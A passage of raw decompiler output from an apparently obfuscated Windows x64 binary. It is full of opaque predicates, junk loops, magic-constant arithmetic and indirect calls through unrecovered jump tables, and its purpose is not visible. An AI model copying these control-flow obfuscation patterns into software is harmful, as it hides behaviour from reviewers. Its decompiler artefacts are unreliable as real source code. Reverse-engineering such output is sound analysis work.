                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1330) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x49e1e8f5;
          uVar43 = *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfe0);
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xe57c948d;
          uVar27 = uVar14 + 0x1098d7b0;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x132c) =
               (uVar27 + (uVar14 ^ uVar27) * 0x1098d7b1 >> 0xb & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x132c) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1328) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1328) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x5afac0e5;
          uVar14 = (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x5d9db28d) -
                   (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x5d9db28d);
          uVar27 = ((*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) -
                    (*(int *)((longlong)auStack_68 + lVar17 + 0x14c4) + -0x40abbed9)) + 0xbf54412aU
                   & 7) + uVar14 ^ uVar14;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1324) = uVar14 == 0;
          uVar14 = uVar27 + uVar14;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1324) & 1) != 0) {
            uVar14 = uVar27;
          }
          UNRECOVERED_JUMPTABLE_00 = (code *)(&PTR_LAB_1400a8510)[(int)uVar14];
          *(undefined8 *)(puVar35 + -0x28) = 0x14007b53a;
          (*UNRECOVERED_JUMPTABLE_00)(uVar43);
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xb52c9de9;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1320) =
               ((uVar14 * 0x5efab380 ^ uVar14 * -0x5d420a99 >> 0xd) >> 0x10 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1320) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x131c) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x131c) & 1) != 0);
          }
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1318) =
               ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0x316b2a67) * 0x4a6aab80 >> 0x1a & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1318) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1314) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1314) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x1aee98ed;
          pWVar39 = *(LPCWSTR *)((longlong)auStack_68 + lVar17 + 0xfe0);
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1310) =
               ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13 ^ 0xcc4dd68d) * 0x6455c297 >> 0x10 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1310) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x130c) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x130c) & 1) != 0);
          }
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1308) =
               (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13) + 0x44364be2 ^ 0xad1190da) * -0x16d824c7 >> 0x1b
               & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1308) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1304) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1304) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14d0) = (int)auStack_68 + iVar13 + 0x27d40ab3;
          *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + -0x7da5a3db;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1300) =
               (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13) + 0x51b459ab ^ 0x887f5bcc) * -0x2634fd99 >> 0x17
               & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1300) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x12fc) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12fc) & 1) != 0);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4);
          lVar18 = (longlong)auStack_68 + lVar17 + 0x14eb;
          uVar42 = (uint)lVar18;
          uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42 ^ 0x8f2c13bb;
          uVar27 = DAT_1400c3820 + (uVar27 * -0x6e754880 ^ uVar27 * -0x2cdcea91 >> 0xd);
          bVar25 = (byte)DAT_1400c3820 ^ (byte)lVar18;
          bVar48 = ((ulonglong)
                    ((uVar14 << (bVar25 & 0x1f) | uVar14 >> 0x20 - (bVar25 & 0x1f)) ^
                    (uVar42 << (bVar25 & 0x1f) | uVar42 >> 0x20 - (bVar25 & 0x1f))) * 0x6934995b) %
                   0xfff1 == ((ulonglong)
                              ((uVar14 ^ uVar42) << (bVar25 & 0x1f) |
                              (uVar14 ^ uVar42) >> 0x20 - (bVar25 & 0x1f)) * 0x6934995b) % 0xfff1;
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x32b38d6b;
          uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x32b38d6b;
          if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar42) + 0xf3c10d70 ^
               0xa7eb0525) * 0x542a0855 & 0x80000000) == 0) {
            bVar48 = bVar48 && uVar14 + 0x4f8ef7cc + (uVar14 ^ uVar14 + 0x4f8ef7cc) * 0x4f8ef7cd ==
                               uVar37 + 0x4f8ef7cc + (uVar37 ^ uVar37 + 0x4f8ef7cc) * 0x4f8ef7cd;
          }
          uVar14 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x81a56c3bU ^ 0xc4576e1a;
          uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x81a56c3bU ^ 0xc4576e1a;
          uVar42 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xec5b55e9;
          uVar38 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xec5b55e9;
          puVar36 = puVar35;
          lVar18 = DAT_1400ab110;
          lVar19 = DAT_1400ab108;
          DAT_1400c3820 = uVar27;
          if (!(bool)((bVar48 | (uVar14 * -0x6feef800 | uVar14 * 0x45f20221 >> 0x15) ==
                                (uVar37 * -0x6feef800 | uVar37 * 0x45f20221 >> 0x15) + 1) &
                     (bVar48 | uVar42 + 0xebe28087 + (uVar42 ^ uVar42 + 0xebe28087) * -0x141d7f79 ==
                               uVar38 + 0xebe28087 + (uVar38 ^ uVar38 + 0xebe28087) * -0x141d7f79)))
          {
            *(undefined8 *)(puVar35 + -8) = 0x14007bacf;
            lVar20 = FUN_1400a69b0();
            lVar20 = -lVar20;
            puVar28 = (uint *)(puVar35 + lVar20);
            *(undefined8 *)(puVar35 + lVar20 + -8) = 0x14007badf;
            lVar21 = FUN_1400a69b0();
            lVar21 = -lVar21;
            pdVar32 = (double *)(puVar35 + lVar21 + lVar20);
            *(undefined8 *)(puVar35 + lVar21 + lVar20 + -8) = 0x14007baef;
            lVar22 = FUN_1400a69b0();
            lVar22 = -lVar22;
            *puVar28 = 0x7baa1f62;
            uVar14 = (*puVar28 ^ 0xafa6ecd9) * -0x61c8864f;
            uVar14 = uVar14 ^ uVar14 >> 7;
            *pdVar32 = (double)(int)uVar14;
            *puVar28 = (uint)(longlong)*pdVar32;
            puVar35[lVar22 + lVar21 + lVar20] = 0x2a;
            puVar35[lVar22 + lVar21 + lVar20 + 1] = 0x54;
            puVar35[lVar22 + lVar21 + lVar20 + 2] = 0x28;
            puVar35[lVar22 + lVar21 + lVar20 + 3] = 0x36;
            uVar43 = CONCAT44(uVar14,uVar14);
            *(undefined8 *)(puVar35 + lVar22 + lVar21 + lVar20 + -8) = 0x14007bb48;
            lVar23 = FUN_1400a69b0();
            puVar36 = puVar35 + -lVar23 + lVar22 + lVar21 + lVar20;
            *(undefined8 *)(puVar35 + -lVar23 + lVar22 + lVar21 + lVar20) = uVar43;
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x6b11102b;
          uVar27 = uVar14 + 0x63e38986;
          *(bool *)((longlong)auStack_68 +
                   (ulonglong)
                   (uint)((*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x37be8239) -
                         (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + -0x37be8239)) + lVar17
                   + 0x12f8) = (uVar27 + (uVar14 ^ uVar27) * 0x63e38987 >> 0xe & 1) == 0;
          puVar35 = puVar36;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12f8) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x12f4) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12f4) & 1) != 0);
            uVar27 = (int)auStack_68 + 0x14eb + iVar13;
            iVar15 = uVar27 * 0x9e37;
            uVar37 = iVar15 + 0x9639;
            uVar14 = iVar15 + 0x6a58;
            bVar48 = ((uVar37 ^ (uVar37 & 0xffff) >> 7) * 0xf301 + 0xac67 & 0xffff) ==
                     ((uVar14 ^ (uVar14 & 0xffff) >> 7) * 0xf301 + 0x583b & 0xffff);
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc5e2c63e;
            uVar37 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0xc5e2c63e;
            if ((((*(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ uVar27) + 0xe5341c90 ^
                 0x1115d2) * 0x284a1800 >> 0x18 & 1) == 0) {
              bVar48 = bVar48 && (uVar14 * -0x1a076280 ^ uVar14 * -0x54340ec5 >> 0xd) ==
                                 (uVar37 * -0x1a076280 ^ uVar37 * -0x54340ec5 >> 0xd);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x98b94bcb;
            uVar27 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14e4) ^ 0x98b94bcb;
            uVar37 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x951d3e8bU ^ 0x26fa3a67;
            uVar42 = *(int *)((longlong)auStack_68 + lVar17 + 0x14e4) + 0x951d3e8bU ^ 0x26fa3a67;
            if (!(bool)((bVar48 | (uVar14 * -0x7e236280 ^ uVar14 * 0x1303b93b >> 0xd) ==
                                  (uVar27 * -0x7e236280 ^ uVar27 * 0x1303b93b >> 0xd) + 1) &
                       (bVar48 | (uVar37 * 0x38276800 | uVar37 * -0x4c18fb13 >> 0x15) ==
                                 (uVar42 * 0x38276800 | uVar42 * -0x4c18fb13 >> 0x15)))) {
              *(undefined8 *)(puVar36 + -8) = 0x14007bd92;
              lVar20 = FUN_1400a69b0();
              lVar20 = -lVar20;
              puVar28 = (uint *)(puVar36 + lVar20);
              *(undefined8 *)(puVar36 + lVar20 + -8) = 0x14007bda2;
              lVar21 = FUN_1400a69b0();
              lVar21 = -lVar21;
              pdVar32 = (double *)(puVar36 + lVar21 + lVar20);
              *(undefined8 *)(puVar36 + lVar21 + lVar20 + -8) = 0x14007bdb2;
              lVar22 = FUN_1400a69b0();
              lVar22 = -lVar22;
              *puVar28 = 0x43fccda;
              uVar14 = (*puVar28 ^ 0x2bcc3ad6) * -0x61c8864f;
              uVar14 = uVar14 ^ uVar14 >> 7;
              *pdVar32 = (double)(int)uVar14;
              *puVar28 = (uint)(longlong)*pdVar32;
              puVar36[lVar22 + lVar21 + lVar20] = 0x69;
              puVar36[lVar22 + lVar21 + lVar20 + 1] = 0x57;
              puVar36[lVar22 + lVar21 + lVar20 + 2] = 0x51;
              puVar36[lVar22 + lVar21 + lVar20 + 3] = 0x46;
              uVar43 = CONCAT44(uVar14,uVar14);
              *(undefined8 *)(puVar36 + lVar22 + lVar21 + lVar20 + -8) = 0x14007be0b;
              lVar23 = FUN_1400a69b0();
              puVar35 = puVar36 + -lVar23 + lVar22 + lVar21 + lVar20;
              *(undefined8 *)(puVar36 + -lVar23 + lVar22 + lVar21 + lVar20) = uVar43;
            }
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + -0x58fdf4fd;
          *(undefined8 *)(puVar35 + -0x28) = 0x14007be47;
          FUN_140088ed0(lVar19,lVar18,pWVar39);
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xc60b59f4;
          uVar27 = uVar14 + 0xdaee618e;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x12f0) =
               (uVar27 + (uVar14 ^ uVar27) * -0x25119e71 >> 0x14 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12f0) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x12ec) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12ec) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + -0x4e5d3f09;
          *(undefined1 *)((longlong)auStack_68 + lVar17 + 0x14c3) = 1;
LAB_14007c49d:
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xed7fa2ef;
          uVar27 = uVar14 + 0xfaba47ef;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x12b0) =
               (uVar27 + (uVar14 ^ uVar27) * -0x545b811 >> 0x12 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12b0) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x12ac) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12ac) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + -0x61dd7837;
          *(undefined8 *)(puVar35 + -0x28) = 0x14007c57e;
          FUN_140040280((undefined1 *)((longlong)auStack_68 + lVar17 + 0x9d8),0,0x400);
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x7a5f293;
          uVar27 = uVar14 + 0xa61c8d03;
          *(bool *)((longlong)auStack_68 +
                   (ulonglong)
                   (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x64bf681bU ^
                   *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x64bf681bU) + lVar17 + 0x12a8
                   ) = (uVar27 + (uVar14 ^ uVar27) * -0x59e372fd >> 0x17 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12a8) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x12a4) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12a4) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + 0x6888bf95;
          bVar25 = *(byte *)((longlong)auStack_68 + lVar17 + 0x14c3);
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x7d7006a5;
          uVar27 = uVar14 + 0xc13427e2;
          *(bool *)((longlong)auStack_68 +
                   (ulonglong)
                   (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xa9d83775U ^
                   *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xa9d83775U) + lVar17 + 0x12a0
                   ) = (uVar27 + (uVar14 ^ uVar27) * -0x3ecbd81d >> 3 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x12a0) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x129c) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x129c) & 1) != 0);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x9770d5f6;
          uVar27 = uVar14 + 0xa288cd85;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1298) =
               (uVar27 + (uVar14 ^ uVar27) * -0x5d77327b >> 0x17 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1298) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1294) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1294) & 1) != 0);
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14e0) = (int)auStack_68 + iVar13 + -0x7383b0c1;
          if ((bVar25 & 1) == 0) {
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0x9c62aa01;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1290) =
                 ((uVar14 * 0x70440e80 ^ uVar14 * -0x71f77e3 >> 0xd) >> 7 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1290) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x128c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x128c) & 1) != 0);
            }
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1288) =
                 ((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x4939cb8f) * 0x35a0e2b5 >> 0x10 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1288) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1284) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1284) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x686864eb
            ;
            *(bool *)((longlong)auStack_68 +
                     (ulonglong)
                     (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xd5f0b1e9U ^
                     *(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0xd5f0b1e9U) + lVar17 +
                     0x1280) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0xe9c35437 ^ 0xdc0e2515) * 0x6b891800 >>
                  0x18 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1280) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x127c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x127c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) =
                 (int)auStack_68 + iVar13 + -0x63fc8441;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1278) =
                 (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13) + 0x401cd8a ^ 0xf3df3302) * -0x8210177 >> 0x1e
                 & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1278) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x1274) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1274) & 1) != 0);
            }
            uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                     (int)auStack_68 + 0x14eb + iVar13 ^ 0xeb0cb31;
            uVar27 = uVar14 + 0xe189c391;
            *(bool *)((longlong)auStack_68 + lVar17 + 0x1270) =
                 (uVar27 + (uVar14 ^ uVar27) * -0x1e763c6f >> 0x1d & 1) == 0;
            if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1270) & 1) == 0) {
              uVar14 = 0;
              do {
                uVar14 = uVar14 + 1;
                *(bool *)((longlong)auStack_68 + lVar17 + 0x126c) =
                     uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
              } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x126c) & 1) != 0);
            }
            *(int *)((longlong)auStack_68 + lVar17 + 0x14d8) = (int)auStack_68 + iVar13 + 0x7fd79867
            ;
            *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xee8) = &LAB_14007cc3f;
                    /* WARNING: Could not recover jumptable at 0x00014007cc3d. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (**(code **)((longlong)auStack_68 + lVar17 + 0xee8))
                      (DAT_1400ab108,DAT_1400ab110,(longlong)auStack_68 + lVar17 + 0x9d8);
            return;
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x3daf36be;
          uVar27 = uVar14 + 0x7b9666b4;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1138) =
               (uVar27 + (uVar14 ^ uVar27) * 0x7b9666b5 >> 6 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1138) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1134) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1134) & 1) != 0);
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x9e4d1bad;
          uVar27 = uVar14 + 0xe80519c1;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1130) =
               (uVar27 + (uVar14 ^ uVar27) * -0x17fae63f >> 1 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1130) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x112c) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x112c) & 1) != 0);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf60) = 0x14007fb1b;
                    /* WARNING: Could not recover jumptable at 0x00014007fb19. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (**(code **)((longlong)auStack_68 + lVar17 + 0xf60))();
            return;
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14dc) = (int)auStack_68 + iVar13 + 0x9778aab;
          *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfc8) = 0;
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0xd7f19e04;
          uVar27 = uVar14 + 0x3ebdbc88;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1128) =
               (uVar27 + (uVar14 ^ uVar27) * 0x3ebdbc89 >> 0x11 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1128) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1124) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1124) & 1) != 0);
          }
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1120) =
               (((*(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                 (int)auStack_68 + 0x14eb + iVar13) + 0x3cc5bdfd ^ 0x4fba9b13) * -0x6c88800 >> 0x1c
               & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1120) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x111c) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x111c) & 1) != 0);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf78) = 0x14007fca0;
                    /* WARNING: Could not recover jumptable at 0x00014007fc9e. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (**(code **)((longlong)auStack_68 + lVar17 + 0xf78))();
            return;
          }
          *(int *)((longlong)auStack_68 + lVar17 + 0x14c8) = (int)auStack_68 + iVar13 + -0x2099d4d9;
          *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xfd0) = 0;
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x72840f7a;
          *(bool *)((longlong)auStack_68 + lVar17 + 0x1118) =
               ((uVar14 * 0x43653c80 ^ uVar14 * 0x2a86ca79 >> 0xd) >> 0xd & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1118) & 1) == 0) {
            uVar14 = 0;
            do {
              uVar14 = uVar14 + 1;
              *(bool *)((longlong)auStack_68 + lVar17 + 0x1114) =
                   uVar14 < ((int)auStack_68 + 0x14eb + iVar13 & 3U) + 1;
            } while ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1114) & 1) != 0);
            *(undefined8 *)((longlong)auStack_68 + lVar17 + 0xf98) = 0x14007fd9f;
                    /* WARNING: Could not recover jumptable at 0x00014007fd9d. Too many branches */
                    /* WARNING: Treating indirect jump as call */
            (**(code **)((longlong)auStack_68 + lVar17 + 0xf98))();
            return;
          }
          uVar14 = *(uint *)((longlong)auStack_68 + lVar17 + 0x14ec) ^
                   (int)auStack_68 + 0x14eb + iVar13 ^ 0x7467cee3;
          uVar27 = uVar14 + 0xe8e391a;
          *(bool *)((longlong)auStack_68 +
                   (ulonglong)
                   (uint)((*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x493fce33) -
                         (*(int *)((longlong)auStack_68 + lVar17 + 0x14cc) + 0x493fce33)) + lVar17 +
                   0x1110) = (uVar27 + (uVar14 ^ uVar27) * 0xe8e391b >> 0x17 & 1) == 0;
          if ((*(byte *)((longlong)auStack_68 + lVar17 + 0x1110) & 1) == 0) {
            *(undefined1 **)((longlong)auStack_68 + lVar17 + 0xf88) = &LAB_14007fe31;
            UNRECOVERED_JUMPTABLE_00 = *(code **)((longlong)auStack_68 + lVar17 + 0xf88);
